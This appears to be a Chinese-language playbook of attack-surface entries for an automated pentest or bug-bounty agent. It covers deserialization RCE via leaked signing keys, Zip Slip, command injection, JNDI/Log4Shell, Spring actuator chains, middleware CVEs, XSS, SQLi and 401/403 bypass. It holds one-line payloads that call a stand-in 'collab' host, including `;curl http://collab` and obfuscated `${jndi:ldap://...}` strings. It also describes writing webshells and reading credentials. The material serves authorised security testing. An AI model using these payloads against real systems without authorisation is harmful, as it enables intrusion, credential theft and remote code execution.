**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- 還原/猜出簽章 key（預設、弱、洩漏於 .env/.git/GitHub/Flask debug PIN/Werkzeug console）
- Laravel APP_KEY → CVE-2018-15133：X-XSRF-TOKEN/cookie 走 unserialize gadget（PHPGGC）RCE
- Rails secret_key_base → cookie 內 Marshal.load（CVE-2019-5420 dev、或 signed cookie 含 Marshal）→ RCE
- Django SECRET_KEY + PickleSerializer session / 偽造 password-reset token
- Flask：若 session 走 server-side pickle（flask-session/自訂）而非純 client cookie → key 即 RCE；純 client 只到身分偽造，需明講差別
- 不要停在『有 HMAC 簽章所以安全』——key 常可還原，漏測 key 來源=把 RCE 降級成資訊洩漏

**為何常出 RCE**：簽章 key 控制的是伺服器端反序列化器（Marshal/pickle/PHP unserialize）；還原 key → 偽造合法簽章的序列化 payload → gadget 執行程式碼

**偵測提示**：cookie 形狀（flask 兩點、rails `--`、JWT eyJ）；Set-Cookie 名稱；洩漏檔內 32/64 字元 base64 key 字串（APP_KEY=base64:...）

**實例**：Laravel APP_KEY 反序列化 RCE CVE-2018-15133；Rails secret_key_base CVE-2019-5420

**執行 skill**：`deserialization-insecure`

## deserialization-insecure — 測繪看到 backup / restore / import config / export / migrate / restore-from-file / f

**面（測繪產物）**：測繪看到 backup / restore / import config / export / migrate / restore-from-file / firmware upload / DB import / template import / plugin install / 『下載系統設定』『還原』；接受 .tar.gz/.zip/.bak/.xml/.json 上傳；filename 參數。

**node_types**（retriever 按此取）：`endpoint` · `upload-form` · `param` · `service`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- 解壓縮 → Zip Slip 路徑穿越（`../../` 寫 webshell / cron / authorized_keys / 啟動腳本）RCE
- 還原內容被反序列化/eval（PHP serialize、pickle、Java、YAML.load、XML/XXE）→ gadget RCE
- 還原觸發 shell（tar/gzip/mysql 走 system()）→ filename 或內嵌欄位 CMDi
- 匯入 template 內 SSTI / 試算表公式 / EL
- archive 內 symlink → 任意讀寫
- 不要停在『上傳成功，只是設定檔』——restore 的解析/落地路徑才是 sink

**為何常出 RCE**：restore 路徑把攻擊者控制的 archive 解壓/解析，帶穿越或不安全反序列化/shell-out → 寫檔到可執行位置或直接觸發 gadget

**偵測提示**：端點名 backup/restore/import/export/migrate；multipart 接受 archive；『Download configuration』『Restore』按鈕；Content-Type gzip/zip/x-tar

**實例**：Zip Slip（Snyk 揭露，多產品受影響）；WordPress plugin import RCE；GitLab/Jenkins backup-restore 鏈

**執行 skill**：`deserialization-insecure`

## deserialization-insecure — admin 的 import/restore/backup 功能：Import settings、Restore backup、Upload config、Im

**面（測繪產物）**：admin 的 import/restore/backup 功能：Import settings、Restore backup、Upload config、Import users/CSV、Load workspace、.bak/.zip/.tar 上传后服务端解析/解包。测绘会看到一个接收「结构化文件」并在服务端反序列化/解压的入口。

**node_types**（retriever 按此取）：`upload-form` · `endpoint` · `admin-function`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- 上传构造的序列化 blob：Java ser 魔数 ac ed 00 05、PHP O:、Python pickle、.NET BinaryFormatter、Ruby Marshal；框架已知则上 ysoserial 对应 gadget
- Zip Slip：archive entry 里放 ../ 路径覆写 webshell/cron/authorized_keys
- config 是 XML 则测 XXE（file/SSRF/OOB）
- CSV 再导出场景测 formula injection
- 确认解包/反序列化路径写出到 webroot 或 exec 目录之外的越界

**為何常出 RCE**：insecure deserialization 是直达 RCE；Zip Slip 把攻击者文件写进 webroot/cron 即 RCE。这是典型「upload 停在 untested」的高危面。

**偵測提示**：预期 import 格式的 content-type/magic byte；框架指纹（Spring/Struts/Laravel/Rails）驱动 gadget 选择；反序列化点 OOB 回调；文件被写到 extract dir 之外。

**實例**：Zip Slip（Snyk 2018 全行业）；Jenkins/Confluence/WebLogic Java deserialization RCE

**執行 skill**：`deserialization-insecure`

## cmdi-command-injection — 測繪看到診斷/網路工具面板：ping / traceroute / nslookup / whois / DNS lookup / connectivity t

**面（測繪產物）**：測繪看到診斷/網路工具面板：ping / traceroute / nslookup / whois / DNS lookup / connectivity test / speed test / SNMP walk；param 名 host= ip= target= domain= addr= cmd= iface= url=；路由器/NAS/印表機/IoT web UI、admin『系統工具』頁。

**node_types**（retriever 按此取）：`endpoint` · `param` · `form-field` · `service`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- shell metachar 注入 host/target 欄位：`;id` `|id` `$(id)` 反引號 `%0aid` 換行 `&&` `||`
- 無回顯時走 OOB/盲打：`;curl http://collab` `;nslookup collab` 時間差 `;sleep 10`
- metachar 被過濾時走 argument injection：ping `-f`、curl `-o /path` 寫檔、`-oProxyCommand`、`--`
- 二階：值先存後被 cron/backup/log 輪替的 shell 腳本取用
- 不要停在『輸入有做 IP 格式驗證』——先試 OOB + 參數注入再放棄

**為何常出 RCE**：值被串進 system()/exec()/popen()/Runtime.exec("sh -c ...") 的 shell 字串 → 以 web 或 root 身分執行任意命令

**偵測提示**：param host/ip/target/domain/addr/cmd/ping/iface；『Diagnostics』『Network Tools』『System Tools』頁；回應內含 PING statistics/TTL；路由器/NAS/印表機指紋

**實例**：大量路由器/NAS diagnostic ping RCE（D-Link/Netgear/群暉多筆 CVE）；argument-injection GHSA

**執行 skill**：`cmdi-command-injection`

## cmdi-command-injection — admin 里喂给 shell/OS 命令的字段：cron/scheduled job 命令、backup 脚本路径、run command、ping/trac

**面（測繪產物）**：admin 里喂给 shell/OS 命令的字段：cron/scheduled job 命令、backup 脚本路径、run command、ping/traceroute/nslookup 网络诊断工具、ffmpeg/imagemagick 选项、webhook shell hook、git repo URL、自定义 exec 集成。测绘会看到一个「诊断/自动化/集成」类合法功能。

**node_types**（retriever 按此取）：`param` · `admin-function` · `endpoint`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- 命令分隔符：; | & `$()` %0a 换行
- argument injection：git --upload-pack、ssh -o ProxyCommand、ImageTragick、tar --checkpoint-action、-o 参数注入（把「安全 wrapper」变 RCE）
- filename/param 里的换行注入
- 无输出时用 OOB（nslookup $(...) 的 DNS 回调、sleep timing）盲测

**為何常出 RCE**：直接 OS 命令执行；argument injection 把看似受控的 wrapper 变成任意执行。诊断类合法功能红队最爱当 RCE。

**偵測提示**：OOB DNS on nslookup/curl；sleep timing；错误输出回显；network-tools / diagnostics / 备份 页面是首选目标。

**實例**：路由器/appliance admin 的 ping 诊断 RCE（巨大一类）；ImageTragick（CVE-2016-3714）

**執行 skill**：`cmdi-command-injection`

## jndi-injection — 測繪看到 Java 應用（X-Powered-By/jsessionid/.jsp/.do/.action Struts、Spring Boot）且有把使用者字

**面（測繪產物）**：測繪看到 Java 應用（X-Powered-By/jsessionid/.jsp/.do/.action Struts、Spring Boot）且有把使用者字串寫進 log 或 naming context 的面：User-Agent/X-Forwarded-For/Referer/Host 被記錄、搜尋框、username、filename；Log4j2/Logback、InitialContext.lookup、SpEL/OGNL。

**node_types**（retriever 按此取）：`header` · `param` · `form-field` · `endpoint` · `service`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- 每個 header + param + 儲存欄位注入 `${jndi:ldap://collab/a}` / `${jndi:dns://collab}` → OOB（logging 是隱形 sink）
- WAF 繞過混淆：`${${lower:j}ndi:${lower:l}dap://...}`、`${jndi:${env:X:-ldap}://...}`
- Struts Content-Type OGNL（CVE-2017-5638 `%{...}`）、SpEL 注入 Spring param/header
- 不要停在『沒看到反射』——JNDI/EL 的觸發點常在 log 或後端求值，前端不回顯

**為何常出 RCE**：JNDI lookup 拉遠端物件反序列化 / EL 表達式在伺服器求值 → Runtime.exec；記錄動作即觸發，無需回顯

**偵測提示**：Java 指紋（jsessionid、.jsp、.do/.action、Spring Boot whitelabel）；任何最終進 log 的 header/欄位；Struts multipart

**實例**：Log4Shell CVE-2021-44228；Struts2 OGNL CVE-2017-5638

**執行 skill**：`jndi-injection`

## bb-actuator-cloud-chain — 版本/中间件预检发现 Spring Boot（favicon hash、/error whitelabel、X-Application-Context 头），暴

**面（測繪產物）**：版本/中间件预检发现 Spring Boot（favicon hash、/error whitelabel、X-Application-Context 头），暴露 management endpoints /actuator/*、/env、/heapdump、/jolokia、/gateway/routes、/refresh，或 Eureka/Nacos。测绘会看到一个 service/version-banner + 一组管理端点。

**node_types**（retriever 按此取）：`endpoint` · `service` · `version-banner`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- 枚举 actuator 路径；/env + /refresh 属性覆盖（改恶意 datasource → JNDI；spring.cloud... 注入）
- /jolokia → MBean → createJNDIRealm / logback reloadByURL → RCE
- /heapdump → grep tokens/secrets/凭证
- /gateway/routes SSRF → 从 SSRF 打 169.254.169.254 云 role 凭证
- Eureka/Nacos 未授权 → 注册恶意实例 / 配置注入

**為何常出 RCE**：actuator env+refresh 与 jolokia 是有据可查的 RCE 链；heapdump → 凭证 → RCE。这正是 corpus 漏掉的「中间件版本 → RCE」典范。

**偵測提示**：/actuator 返 200 + beans/env JSON；X-Application-Context 头；heapdump 二进制；jolokia list；favicon.ico hash。

**實例**：Spring Boot Actuator jolokia/logback RCE（Spaceraccoon writeup）；/env → H2 JDBC RCE

**執行 skill**：`bb-actuator-cloud-chain`

## bb-version-cve-precheck — 版本指纹显示 JBoss/WildFly/WebLogic/Tomcat/GlassFish 等 Java app server；暴露 /invoker/JMX

**面（測繪產物）**：版本指纹显示 JBoss/WildFly/WebLogic/Tomcat/GlassFish 等 Java app server；暴露 /invoker/JMXInvokerServlet、/jmx-console、/web-console、JBossMQ、Tomcat manager、T3/IIOP（WebLogic 7001）、AJP 8009、管理端口 9990。测绘会看到 service + version-banner + 中间件专属路径/端口。

**node_types**（retriever 按此取）：`service` · `version-banner` · `endpoint`

**必測包**（漏測 = 別人 RCE 我資訊洩漏的分岔）：
- manager/jmx-console 默认口令
- JMXInvokerServlet Java 反序列化（ysoserial）
- WebLogic T3/IIOP 反序列化：CVE-2015-4852 / 2017-10271 / 2019-2725 / 2020-2883
- Tomcat manager 部署 .war、Tomcat AJP Ghostcat（CVE-2020-1938）、PUT .jsp（CVE-2017-12615）
- 版本 → CVE 精确映射后验可利用性（而非只报版本旧）

**為何常出 RCE**：这些中间件有 canonical 未授权 RCE CVE；版本预检可直接映射到可用 exploit。CVE 预检漏跑 = 别人出 RCE 你出版本信息泄漏。

**偵測提示**：server banner / 错误页 / 版本号；开放 8080/8443/8009/7001/9990；中间件专属路径返 200。

**實例**：WebLogic CVE-2017-10271/2019-2725 大规模利用；Tomcat Ghostcat

**執行 skill**：`bb-version-cve-precheck`


## xss-cross-site-scripting — 測繪看到使用者輸入回到 HTML/屬性/JS context，或 SPA bundle 裡有 DOM sink：?q= ?search= ?name= ?msg= ?redirect= ?callback=、錯誤頁回顯參數、個資欄位在別人頁面被渲染

**面（測繪產物）**：測繪看到任何「輸入 → 後續被渲染」的路徑：查詢/搜尋參數回顯、錯誤頁把參數印回來、使用者可填的 profile/備註/檔名/租戶名在他人頁面被顯示、SPA bundle 裡的 `innerHTML` / `document.write` / `location` / `eval` / `dangerouslySetInnerHTML` sink、SVG/HTML 上傳被同源 inline 提供、JSONP callback 參數。ASG 上是 `reflected-param` / `dom-sink` / `stored-field` 掛在 endpoint 或 SPA service 上。

**node_types**（retriever 按此取）：`reflected-param` · `dom-sink` · `stored-field` · `param` · `form-field` · `endpoint` · `service`

**必測包**（漏測 = 整類不設防，不只是少一個 payload）：
- 先定 context 再選 payload：HTML body / 屬性內（是否在引號內）/ `<script>` 內 / URL 屬性 / CSS / JS 字串——context 判錯會把「可注入」誤判成「有過濾」
- 編碼矩陣逐層試：HTML entity、URL、雙重 URL、Unicode escape、UTF-7（legacy）、`\uXXXX`、HTML5 具名實體；伺服器解碼次數與渲染端不一致處就是洞
- DOM XSS 不看回應看 sink：抓 bundle grep `innerHTML|outerHTML|document.write|insertAdjacentHTML|eval|setTimeout\(|location|href\s*=|srcdoc|dangerouslySetInnerHTML`，再回推 source（`location.hash`/`search`/`postMessage`/`localStorage`）
- Stored 路徑逐個追：**我填的值出現在誰的畫面上**——租戶名、組織名、邀請連結的備註、匯出檔的欄位、通知/email 模板
- CSP 存在時測繞過：`unsafe-inline`、寬鬆 `script-src` 白名單上的 JSONP/AngularJS、`base-uri` 缺漏、nonce 可預測、DOM clobbering
- 上傳面交叉：SVG `<script>`、HTML 檔被 `Content-Type: text/html` 同源提供、`Content-Disposition: inline`
- ★關鍵漏測：**API-first 的案子最容易整類跳過**。回應是 JSON 不代表沒有 XSS——看那個 JSON 被哪個前端拿去渲染，sink 在前端不在 API

**為何常出**：它是少數「不需要任何帳號」就能打到其他使用者的類別；在多租戶平台上，一個 stored XSS 在管理介面＝跨租戶接管。而它又是最容易被 API/authz 取向的測試整類略過的——API 回 JSON 時看起來「沒有渲染」，實際 sink 只是搬到了 SPA 裡

**偵測提示**：參數值原樣出現在回應（含錯誤訊息）；SPA bundle 有未經 sanitize 的 sink；`Content-Type: text/html` 的端點吃使用者參數；回應沒有 CSP 或 CSP 含 `unsafe-inline`

**實例**：Django debug 頁 XSS CVE-2017-12794；AngularJS 白名單繞 CSP 系列；SVG 上傳 → stored XSS 多個 H1

**執行 skill**：`xss-cross-site-scripting`

## sqli-sql-injection — 測繪看到吃「查詢條件/排序/分頁/篩選」的參數：?filter= ?sort= ?orderBy= ?q= ?where= ?groupBy=、search/query/list/report/export 端點、GraphQL 的 filter 物件

**面（測繪產物）**：測繪看到任何把使用者輸入帶進查詢的端點：`search` / `query` / `list` / `report` / `export` 端點的篩選與排序參數、分頁的 `orderBy` / `sortField`（最常漏——它通常不能參數化，只能白名單）、報表的動態條件建構器、GraphQL `filter` / `where` 物件、ORM 的 raw 片段。ASG 上是 `query-param` / `search-filter` 掛在 endpoint 上。

**node_types**（retriever 按此取）：`query-param` · `search-filter` · `export-endpoint` · `param` · `endpoint` · `admin-function`

**必測包**（漏測 = 整類不設防）：
- **排序/欄位名參數優先於值參數**：`orderBy` / `sortField` / `groupBy` / `columns` 無法用 prepared statement 綁定，是參數化普及後最後殘存的注入點
- 先分辨「錯誤」與「不同」：boolean 差異（`' AND 1=1--` vs `' AND 1=2--`）回應長度/筆數差；盲注一律先 boolean 再考慮時間
- **時間盲注在生產環境受限**：`SLEEP()` 屬資源佔用，依 scope 規則多半不得使用；改用 boolean/回應差異或條件錯誤
- 二階注入：值存進去時無害，被**另一支**查詢取出拼接時才觸發——註冊名稱、租戶名、備註欄位最常見
- DB 指紋先做再選語法：錯誤訊息、`@@version` / `version()` / `banner`、字串串接運算子差異、註解語法差異
- GraphQL / NoSQL 變體：`filter: {field: {regex: ...}}`、`$where`、`$ne` —— 同一個面換語言
- 篩選繞過：大小寫、內嵌註解 `/**/`、Unicode 同形字（Jackson `charToHex` 的 `ghost-bits-cast-attack`）、分段關鍵字
- ★唯讀證明的邊界：**多數 program 的 scope 規則禁止拖庫**。證明到「查詢條件可被控制」即停（boolean oracle、`version()` 一個值），不得 dump 資料表

**為何常出**：參數化查詢普及後，殘存的注入點集中在「不能綁定」的位置（欄位名、排序方向、動態 IN 清單），而這些正是測試時最少被碰的參數——大家都在測 `?id=`，沒人測 `?orderBy=`

**偵測提示**：單引號造成 500 或回應長度改變；`orderBy` 吃未知欄位名時的錯誤訊息洩漏欄位清單；回應筆數隨布林條件改變；ORM 錯誤訊息帶 SQL 片段

**實例**：ThinkPHP / Django GIS 框架注入；排序參數注入在企業報表系統反覆出現

**執行 skill**：`sqli-sql-injection`

## blocked-bypass — 被擋住的那一刻：伺服器回了一句「不行」，而那句話本身就是下一步的線索

**面（測繪產物）**：任何一次請求收到**授權或上下文層的拒絕**——`401` / `403`、「权限不足」、「Unauthorized: … privilege required」、「not allow anonymous」、「tenantId not present in auth context」、「必傳租戶」、「Method is not allow」。ASG 上這類面應記為 **blocked（附原訊息）**，**不是 tested**。

**node_types**（retriever 按此取）：`blocked-auth` · `blocked-role` · `blocked-tenant` · `blocked-method` · `endpoint`

**必測包**（漏測 = 把「我當時進不去」寫成「這裡沒有洞」）：
- ★**先把「被擋住」與「測過且安全」分開記。** 擋住代表那一層以後的程式碼**完全沒有被測到**；記成陰性會在覆蓋率上留一個假綠燈。「不可驗」是**當時的能力狀態**，不是漏洞的性質
- **擋你的是哪一層**：認證（沒帶憑證）／角色（帶了但權限不足）／上下文（帶了也有權限，但缺租戶等隱含參數）／方法（動詞或路徑形狀不對）。四層的繞過向量完全不同，先分清楚再試
- **blocked-auth**：換 HTTP 動詞與路徑形狀（`//path`、`/path/`、`/path/.`、`/path%2f`、大小寫、`;/`）；換前綴（`/api/v1` vs `/restful/service`，同主機不同前綴的認證要求常常不一致）；舊版本號（v1 vs v2，v1 常漏套新中介層）
- **blocked-role**：找同功能的**另一個端點**（list vs page vs search vs export 常常只有一個掛了檢查）；找 batch／bulk／import 版本；找該資源的「我自己的」變體（`/my/...`）
- **blocked-tenant**：先確認租戶是從 **token** 來還是從**請求**來——body 欄位、標頭（`tenantId` / `tenant-id` / `routerKey` / 廠商自訂的 `*-auth-tenant`）、query 參數各試一輪。**全部回同一句錯誤＝租戶綁在 token 上，這條路死了，記下來別再試**
- **blocked-method**：405 必換動詞；「Method not found」多半是 RPC dispatcher，動詞與路徑形狀都要換
- ★**繞不過去也是結果**：把試過的向量逐條記進 Attempt，否則下一輪會原封不動再試一次。陰性的價值等同陽性

**為何常漏**：拿到 401/403 的當下，最自然的反應是換下一個端點。於是整條路徑被標成「測過」，實際上只測到了門口。而**同一個系統裡會擋的端點與不會擋的端點並存**正是授權缺失的典型樣態——不去敲第二扇門就永遠看不到。

**偵測提示**：回應訊息指名了缺什麼（角色／租戶／憑證）；同一服務下有些端點 200 有些 401；錯誤碼與 `sourceId` 指出是哪一層擋的

**實例**：同一服務裡，一個端點的權限檢查是真的，相鄰端點完全沒檢查；同一主機上一組路徑一律 401，另一組回 200。

**執行 skill**：`401-403-bypass`
